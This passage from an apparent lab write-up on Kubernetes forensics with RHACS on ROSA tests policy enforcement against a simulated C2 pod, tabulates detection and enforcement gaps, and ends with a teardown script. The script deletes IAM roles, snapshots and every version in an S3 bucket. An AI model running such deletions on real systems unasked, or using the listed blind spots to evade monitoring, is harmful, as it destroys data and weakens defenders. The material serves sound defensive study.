| **Network-flow policies don't enforce** | RHACS accepted `KILL_POD_ENFORCEMENT` on an "Unexpected Network Flow Detected" policy and raised the alert, but didn't kill the pod. External peers appear only as **External Entities**. | Block traffic with NetworkPolicies, and treat these policies as alerts only. |

> **Note:** Deploy-time blocking needs the `SCALE_TO_ZERO_ENFORCEMENT` and `UNSATISFIABLE_NODE_CONSTRAINT_ENFORCEMENT` actions, which are what the UI sets. Policy scope labels match **Deployment** labels, not pod-template labels.

The screenshots below come from these one-off tests. The policies were created by hand for each test, so their names (`FT ACS-…`) won't match anything in your cluster unless you recreate them. Your own policies appear under whatever name you give them.

#### Responder blocked by a deploy-time policy

This scenario is not in your cluster unless you create the policy. To reproduce it: create a **deploy-time** policy matching **Privileged Container = true**, with **Response: Enforce**, scoped to the `forensics-tools` namespace, then run `oc debug node/$NODE --to-namespace=forensics-tools -- true`. The blocked pod then appears under **Violations → User Workloads → Attempted** as the `<node>-debug-<suffix>` pod. Delete the policy afterwards, because it also blocks `collector_up`.

This shows enforcement turned against your own responders. `oc debug node` creates a privileged pod, and the deploy-time policy blocked it with the event `Container 'container-00' is privileged`:

![Attempted violation: the oc debug node pod blocked because its container is privileged](images/responder-debug-pod-blocked.png)

Open the **Policy** tab of the same violation to see the rule that did it. The **Policy behavior** panel shows a **Deploy** lifecycle stage with **Response: Enforce**, and **Policy resources** shows it was scoped to the `forensics-tools` namespace:

![Policy tab: deploy-time enforcement of the privileged-container rule, scoped to forensics-tools](images/responder-debug-pod-blocked-policy.png)

#### Kill-pod

This scenario is not in your cluster unless you create the policy. To reproduce it: create a **runtime** policy on an unexpected process with **Response: Enforce → Kill Pod**, scoped to `forensics-victim`, then re-run an attack exec. The violation lands under **Violations → User Workloads → Resolved**, in the `victim-a` row — killed pods are resolved immediately, so it never appears under **Active**.

The **Violation** tab still lists the processes that triggered it, with their arguments and user ID. This alert is all that's left: the pod, its memory and its writable layer were destroyed:

![Resolved kill-pod violation in victim-a: the process events survive, the container does not](images/kill-pod-record.png)

The **Enforcement** tab of the same violation confirms that **Kill Pod** was applied:

![Enforcement tab: "Kill Pod" has been applied once](images/kill-pod-enforcement.png)

#### Network flows

This scenario is not in your cluster unless you create the policy. To reproduce it: create a policy on **Unexpected Network Flow Detected**, then generate traffic that isn't in `victim-c`'s network baseline. The violation appears under **Violations → User Workloads**, in the `victim-c` row.

Each event shows a connection that wasn't in the deployment's network baseline, with the source, destination, port and protocol. Here `victim-c` connected to `victim-b` on port 8080 and to `c2-sim` on port 4444. The alert was raised, but the pod wasn't killed:

![Unauthorized Network Flow in victim-c: unexpected connections to victim-b and c2-sim](images/unexpected-network-flow.png)

**To open it:** go to **Network → Network Graph**. Select your cluster in the **CL** menu, then select the `forensics-victim` and `forensics-c2` namespaces in the **NS** menu.

The graph draws each deployment and the flows between them. `victim-c` carries a violation badge. Traffic to and from outside the cluster is grouped under a single **External Entities** node, so you can't see individual external peers here. The screenshot was taken on a different test cluster, so the cluster name differs:

![Network → Network Graph: the victim and C2 deployments, with external traffic grouped as External Entities](images/network-graph.png)

## Findings

| Area | Result on ROSA HCP 4.22 with RHACS 5.0 |
|---|---|
| Kubelet checkpoint API | ✅ Works through `nodes/proxy` once the API server is granted `nodes/checkpoint` (KB 7008477). Memory, process tree, sockets and environment captured; the container keeps running. |
| Containers with live TCP connections | ⚠️ Checkpoint fails until the sockets are closed with `ss -K`. Capture socket state first. |
| Checkpoint file diff | ⚠️ Misses modified files. Also collect the node overlay `upperdir`. |
| Node memory (AVML) | ✅ Works from a privileged pod, without the AWS SSM agent (which can't be installed on RHCOS nodes, [KB 7010808](https://access.redhat.com/solutions/7010808)). A 16 GiB node took 42 s and produced a 7.3 GB compressed dump. Write it to a PVC, not the node's disk. |
| Node memory (LiME) | ❌ Needs a third-party kernel module, which isn't supported on RHCOS. Use AVML for the whole node, or kubelet checkpointing for one container. |
| Isolation | ✅ NetworkPolicy and relabel cut C2; the pod survives and probes keep passing. |
| Volume, image, logs, node journal | ✅ All work. Cross-namespace volume analysis needs a static snapshot import and an `spc_t` reader. |
| Control-plane audit (RHACS) | ❌ RHACS audit-log policies don't work on HCP. Use forwarded logs in your SIEM. |
| Control-plane audit (forwarded) | ✅ Token JTI, source pod and stale-token are visible. ❌ Client IP is not. |
| CloudTrail | ✅ Real source IP for AWS role misuse. |
| RHACS runtime detection | ✅ Processes, lineage, exec text, file activity (container, and node for host processes). ❌ Failed execs, processes already in the baseline, namespaced API paths in the default policy. |
| RHACS enforcement | ✅ Exec blocking. ⚠️ Fails open, and Central stays HEALTHY. ⚠️ Can block responders. ❌ No enforcement on network flows. ⚠️ Kill-pod destroys evidence. |
| Credential revocation | ✅ ServiceAccount recreation gives 401. ⚠️ IAM "revoke active sessions" alone isn't enough: the stolen web-identity token can get a new session until it expires, so block new assumptions in the role trust policy too. |

## Cleanup

```bash
rosa edit machinepool -c $CLUSTER --autorepair=true forensics
oc delete ns forensics-victim forensics-c2 forensics-tools forensics-analysis
oc delete volumesnapshotcontent victim-d-evidence-import $VSC   # both are Retain, so the EBS snapshot remains
aws ec2 delete-snapshot --snapshot-id $SNAPH
oc delete securedcluster --all -n stackrox; oc delete central --all -n stackrox
oc delete ns stackrox rhacs-operator
oc delete clusterrole forensic-responder kube-apiserver-checkpoints
oc delete clusterrolebinding forensic-responder kube-apiserver-checkpoints
rosa delete machinepool -c $CLUSTER forensics -y; rosa delete machinepool -c $CLUSTER acs -y
rosa delete log-forwarder -c $CLUSTER $FWD_ID -y
aws iam delete-role-policy --role-name ${VICTIM_ROLE} --policy-name AWSRevokeOlderSessions
aws iam delete-role --role-name ${VICTIM_ROLE}
aws iam delete-role-policy --role-name CustomerLogDistribution-$CLUSTER --policy-name logfwd
aws iam delete-role --role-name CustomerLogDistribution-$CLUSTER
aws logs delete-log-group --log-group-name ctllogfwd-$CLUSTER
# After the Object Lock retention period expires. Object Lock buckets are versioned,
# so delete every object version and delete marker; `aws s3 rm` would only add delete markers.
OBJS=$(aws s3api list-object-versions --bucket $BUCKET --output json \
  | jq '{Objects: [(.Versions // [])[], (.DeleteMarkers // [])[] | {Key, VersionId}]}')
echo "$OBJS" | jq -e '.Objects | length > 0' >/dev/null && aws s3api delete-objects --bucket $BUCKET --delete "$OBJS"
aws s3api delete-bucket --bucket $BUCKET
```

## References

* [Red Hat KB 7008477: Forensic container checkpointing in OpenShift Container Platform 4](https://access.redhat.com/solutions/7008477)
* [Red Hat KB 7010808: AWS SSM agent - System Manager on OpenShift ROSA Nodes](https://access.redhat.com/solutions/7010808)
* [AVML](https://github.com/microsoft/avml)
* [Kubernetes: Kubelet Checkpoint API](https://kubernetes.io/docs/reference/node/kubelet-checkpoint-api/)
* [checkpointctl](https://github.com/checkpoint-restore/checkpointctl)
* [RHACS 5.0 documentation](https://docs.redhat.com/en/documentation/red_hat_advanced_cluster_security_for_kubernetes/5.0)
* [Kubernetes: Managing service accounts (bound tokens, credential ID, legacy tokens)](https://kubernetes.io/docs/reference/access-authn-authz/service-accounts-admin/)
* [AWS EKS Best Practices: Incident response and forensics](https://docs.aws.amazon.com/eks/latest/best-practices/incident-response-and-forensics.html)
